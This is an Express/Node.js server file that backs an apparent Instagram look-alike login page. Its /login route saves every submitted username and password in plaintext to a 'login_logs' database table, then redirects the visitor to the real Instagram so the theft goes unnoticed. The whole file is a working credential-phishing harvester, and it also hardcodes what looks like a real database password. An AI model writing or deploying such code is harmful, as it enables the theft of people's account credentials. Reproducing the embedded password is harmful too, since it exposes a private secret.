const express = require("express");
const path = require("path");
const bodyParser = require("body-parser");
const { Pool } = require("pg");

const app = express();
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static(__dirname))

// --- PostgreSQL connection setup ---
const pool = new Pool({
  host: "localhost",          // CHANGE_ME if different
  port: 5432,                 // CHANGE_ME if different
  database: "P_Connect",      // your DB name
  user: "postgres",           // CHANGE_ME if you use another role
  password: "alexcolojoara20088002",  // CHANGE_ME to your actual password
});

// Optional: test the connection when the server starts
pool
  .connect()
  .then((client) => {
    console.log("Connected to PostgreSQL");
    client.release();
  })
  .catch((err) => {
    console.error("Error connecting to PostgreSQL:", err);
  });

// --- Routes ---

app.post("/login", async (req, res) => {
  const { username, password } = req.body;

  // Don't log completely empty submissions (extra safety)
  if (username || password) {
    try {
      await pool.query(
        "INSERT INTO login_logs (username, password) VALUES ($1, $2)",
        [username, password]
      );
    } catch (err) {
      console.error("Error inserting into database:", err);
      // you can decide how to handle this; for testing we still redirect
    }
  }

  // Redirect user (demo)
  return res.redirect("https://www.instagram.com/");
});

// Serve HTML file
app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "InstaPage.html"));
});

const PORT = 3000;
app.listen(PORT, () =>
  console.log(`Test server running at http://localhost:${PORT}`)
);
